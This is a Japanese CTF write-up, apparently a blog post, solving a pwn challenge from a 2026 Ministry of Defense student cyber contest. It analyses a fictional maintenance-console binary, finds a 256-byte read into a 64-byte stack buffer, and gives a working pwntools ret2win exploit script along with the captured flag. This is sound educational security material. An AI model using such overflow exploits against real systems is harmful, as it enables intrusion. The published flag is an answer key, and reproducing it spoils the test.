---
title: 防衛省サイバーコンテスト2026 U-25「合言葉は、いりません」Writeup
description: 防衛省サイバーコンテスト2026 U-25学生大会 Pwn 20点問題 Writeup
date: 2026-11-30 21:02:00 +0900
categories: [CyberSecurity, CTF]
tags: [mofdccu25_2026, pwn]
mermaid: true
---

# modccu25-2026-pwn-no_password_is_required

## Summary

- 「合言葉は、いりません」

ある可搬型野外通信装置(訓練用シミュレータ)の保守コンソールが、ネットワーク上で稼働している。

このコンソールには「保守モード」が存在するが、起動には整備区分コードの照合を要し、通常の操作では到達できない。しかし自己診断機能の入力処理には不備があるようだ。

配布されたバイナリを解析し、整備区分コードを知らないまま保守モードを起動して、アンロックコードを入手せよ。

【本問題はフィクションである】 登場する装置・部隊・状況はすべて教育目的で作成した架空の設定であり、実在の装置や部隊とは関係がない。

> - **Category**: Pwn
> - **Description**:
>   - 20点
> - **Tools & TechStack**:
>   - c
> - **Release**: 2026/11/29
> - **Flag**: `flag{r3t2w1n_f1eld_r4d10_c0ns0le}`
{: .prompt-info }

**配布ファイル**

```
maint_console
```

---

```shell
$ file maint_console
maint_console: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=3639ca2b12b20db3fade7a292d66363f1c3850f7, for GNU/Linux 3.2.0, not stripped

$ checksec --file=maint_console
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```

**実行画面**

```shell
$ ./maint_console
==================================================
 可搬型野外通信装置 保守コンソール (訓練用シミュレータ)
 ※本装置・型式・部隊・状況はすべて架空である。実機ではない。
==================================================

[1] 自己診断
[2] 運用周波数の確認
[3] 保守モード (整備区分コードを要する)
[0] 終了
選択> 1

-- 自己診断モード --
整備員IDを入力せよ:
整備員ID を記録した。自己診断を完了した。異常は検出されなかった。
#...
```

`No PIE` + `No canary found` なので，BoFがあればret2winしやすい構成です．  
Pwndbgで解こうかと思いましたが，アセンブリを読み解くのに時間がかかりそうだったのでGhidraを使用します．

```c
undefined8 main(void)
{
  char local_28 [20];
  int local_14;
  ssize_t local_10;

  setup();
  out("==================================================\n");
  out(&DAT_004021d0);
  out(&DAT_00402228);
  out("==================================================\n");
  while( true ) {
    while( true ) {
      while( true ) {
        while( true ) {
          out(&DAT_00402285);
          out(&DAT_00402298);
          out(&DAT_004022b8);
          out(&DAT_004022f1);
          out(&DAT_004022fd);
          local_10 = read(0,local_28,0xf);
          if (local_10 < 1) {
            return 0;
          }
          local_28[local_10] = '\0';
          local_14 = atoi(local_28);
          if (local_14 != 1) break;
          self_diagnostic();
        }
        if (local_14 != 2) break;
        show_freq();
      }
      if (local_14 != 3) break;
      out(&DAT_00402308);
    }
    if (local_14 == 0) break;
    out(&DAT_004023a8);
  }
  out(&DAT_00402378);
  return 0;
}
```

`main()` を読むと，`read(0,local_28,0xf)` がありますが，バッファ20Byteに対して入力サイズは **0xf = 15** Byteなので，脆弱性ではありません．  
そこで，次にユーザーからの入力が可能な `[1] 自己診断` の内部実装である `self_diagnostic()` を読みます．

## `self_diagnostic()` の整備員ID配列におけるBoF

```c
void self_diagnostic(void)
{
  undefined1 local_48 [64];

  out(&DAT_00402099);
  out(&DAT_004020b7);
  read(0,local_48,0x100);
  out(&DAT_004020d8);
  return;
}
```

整備員IDを格納する配列 `local_48[]` は **0x40 = 64** Byteにもかかわらず，`read()` で標準入力から **0x100 = 256** Byte読んでいます．  
加えて，このバイナリは **No Canary** なため，BoFが可能です．

`self_diagnostic()`

```s
   0x00000000004013c9 <+0>:     endbr64
   0x00000000004013cd <+4>:     push   rbp
   0x00000000004013ce <+5>:     mov    rbp,rsp
   0x00000000004013d1 <+8>:     sub    rsp,0x40
   0x00000000004013d5 <+12>:    lea    rax,[rip+0xcbd]        # 0x402099
   0x00000000004013dc <+19>:    mov    rdi,rax
   0x00000000004013df <+22>:    call   0x401236 <out>
   0x00000000004013e4 <+27>:    lea    rax,[rip+0xccc]        # 0x4020b7
   0x00000000004013eb <+34>:    mov    rdi,rax
   0x00000000004013ee <+37>:    call   0x401236 <out>
   0x00000000004013f3 <+42>:    lea    rax,[rbp-0x40]
   0x00000000004013f7 <+46>:    mov    edx,0x100
   0x00000000004013fc <+51>:    mov    rsi,rax
   0x00000000004013ff <+54>:    mov    edi,0x0
   0x0000000000401404 <+59>:    call   0x401110 <read@plt>
   0x0000000000401409 <+64>:    lea    rax,[rip+0xcc8]        # 0x4020d8
   0x0000000000401410 <+71>:    mov    rdi,rax
   0x0000000000401413 <+74>:    call   0x401236 <out>
   0x0000000000401418 <+79>:    nop
   0x0000000000401419 <+80>:    leave
   0x000000000040141a <+81>:    ret
```

`0x00000000004013f3 <+42>: lea rax,[rbp-0x40]` より，書き込み先の先頭アドレスは `rbp - 0x40` だということが分かります．  
次の **0x8** Byteに `saved rbp` が存在するため，**0x40 + 0x8 = 0x48 = 72** Byteがオフセットになります．

```mermaid
block-beta
  columns 3

  space hi["高位アドレス ↑"] space

  o1["rbp+0x10 ~"] m1["main のフレーム<br/>buf+0x50 ~"] space
  o2["rbp+0x08"] m2["リターンアドレス (8 B)<br/>buf+0x48"] space
  o3["rbp+0x00"] m3["saved RBP (8 B)<br/>buf+0x40"] p3["<- RBP"]
  o4["rbp-0x40"] m4["buf (0x40 = 64 B)<br/>buf+0x00 ~ buf+0x3f"] p4["<- RSP"]

  space lo["低位アドレス ↓"] space

  classDef label fill:none,stroke:none,color:#000000
  classDef caller fill:none,stroke:#9e9e9e,color:#000000
  classDef ret fill:none,stroke:#c0392b,color:#000000
  classDef rbp fill:none,stroke:#b8860b,color:#000000
  classDef buf fill:none,stroke:#1e88e5,color:#000000

  class hi,lo,o1,o2,o3,o4,p3,p4 label
  class m1 caller
  class m2 ret
  class m3 rbp
  class m4 buf
```

## ジャンプ先の関数を特定

```c
void enter_maintenance(void)
{
  undefined1 local_78 [96];
  size_t local_18;
  int local_c;

  out(&DAT_00402008);
  out(&DAT_00402030);
  local_c = open("flag.txt",0);
  if (local_c < 0) {
    err(&DAT_00402058);
                    /* WARNING: Subroutine does not return */
    _exit(1);
  }
  local_18 = read(local_c,local_78,0x60);
  if (0 < (long)local_18) {
    write(1,local_78,local_18);
  }
  close(local_c);
  out(&DAT_00402097);
                    /* WARNING: Subroutine does not return */
  _exit(0);
}
```

Ghidraで関数一覧を見ると，どこからも呼ばれていない `enter_maintenance()` がありました．  
`open("flag.txt",0)` があるので，これでret2winします．

## スクリプトを書く

`elf.symbols['enter_maintenance']` でジャンプ先アドレスを取得していますが，今回のバイナリは **No PIE** なので定数アドレスで書いても解けます．

```python
from pwn import *

elf = context.binary = ELF('./maint_console')
p = remote('pwn-01.ctfd.contest', 30001)

# 0x40(buf) + 0x8(saved rbp) = 72 で return address
offset = 72
target = elf.symbols['enter_maintenance'] # 0x40130b

payload = b'A' * offset + p64(target)

p.sendlineafter(b'> ', b'1')
p.sendafter('整備員IDを入力せよ: '.encode(), payload)

print(p.recvall(timeout=3).decode().strip())
```

**スクリプト実行結果**

```shell
$ python3 maint_console.py
#...
整備員ID を記録した。自己診断を完了した。異常は検出されなかった。

[*] 保守モードへ移行した。
[*] アンロックコード: flag{r3t2w1n_f1eld_r4d10_c0ns0le}
```

---

## Notes

## References
